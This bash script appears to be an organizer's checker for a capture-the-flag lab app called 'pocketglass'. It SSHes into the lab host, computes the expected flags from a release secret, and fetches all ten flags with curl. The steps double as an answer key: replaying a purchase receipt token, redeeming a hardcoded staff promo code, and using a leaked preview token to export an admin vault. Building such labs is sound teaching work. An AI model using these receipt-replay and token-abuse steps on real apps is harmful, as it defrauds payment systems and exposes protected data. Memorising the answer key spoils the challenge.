#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."
KEY="keys/ctfbuilder_ed25519"; PORT=2212; HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=60)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
check() {
    local n="$1" got="$2" want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'pocketglass-legendary-walletflow:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then echo "flag $n: OK ($got)"; else echo "flag $n: MISMATCH got='$got' want='$want'" >&2; exit 1; fi
}
jget() { python3 -c "import sys,json;print(json.load(sys.stdin)['$1'])"; }

echo "== Service status =="; SSH "systemctl is-active pocketglass.service"

R=$(SSH "curl -s http://127.0.0.1:5000/api/ping"); check 1 "$(echo "$R" | jget flag_1)"
R=$(SSH "curl -s http://127.0.0.1:5000/api/integrity/info"); check 2 "$(echo "$R" | jget flag_2)"
R=$(SSH "curl -s -X POST http://127.0.0.1:5000/api/iap/restore"); check 3 "$(echo "$R" | jget flag_3)"
R=$(SSH "curl -s -X POST -H 'Content-Type: application/json' -d '{\"item\":\"credits_99c\"}' http://127.0.0.1:5000/api/iap/purchase")
check 4 "$(echo "$R" | jget flag_4)"
TOK=$(echo "$R" | jget receipt_token)
SSH "curl -s -X POST -H 'Content-Type: application/json' -d '{\"receipt_token\":\"$TOK\"}' http://127.0.0.1:5000/api/iap/validate" >/dev/null
R=$(SSH "curl -s -X POST -H 'Content-Type: application/json' -d '{\"receipt_token\":\"$TOK\"}' http://127.0.0.1:5000/api/iap/validate"); check 5 "$(echo "$R" | jget flag_5)"
R=$(SSH "curl -s -X POST -H 'Content-Type: application/json' -d '{\"receipt_token\":\"$TOK\"}' http://127.0.0.1:5000/api/iap/validate"); check 6 "$(echo "$R" | jget flag_6)"
R=$(SSH "curl -s http://127.0.0.1:5000/api/whale/tier"); check 7 "$(echo "$R" | jget flag_7)"
R=$(SSH "curl -s -X POST -H 'Content-Type: application/json' -d '{\"code\":\"DWP-STAFF-PREVIEW-22\"}' http://127.0.0.1:5000/api/promo/redeem"); check 8 "$(echo "$R" | jget flag_8)"
R=$(SSH "curl -s -H 'X-Preview-Token: preview_9c4e1a7b3d0f' http://127.0.0.1:5000/api/admin/vault/preview"); check 9 "$(echo "$R" | jget flag_9)"
R=$(SSH "curl -s -X POST -H 'X-Preview-Token: preview_9c4e1a7b3d0f' http://127.0.0.1:5000/api/admin/vault/export"); check 10 "$(echo "$R" | jget root_flag)"

echo; echo "All 10 flags verified."
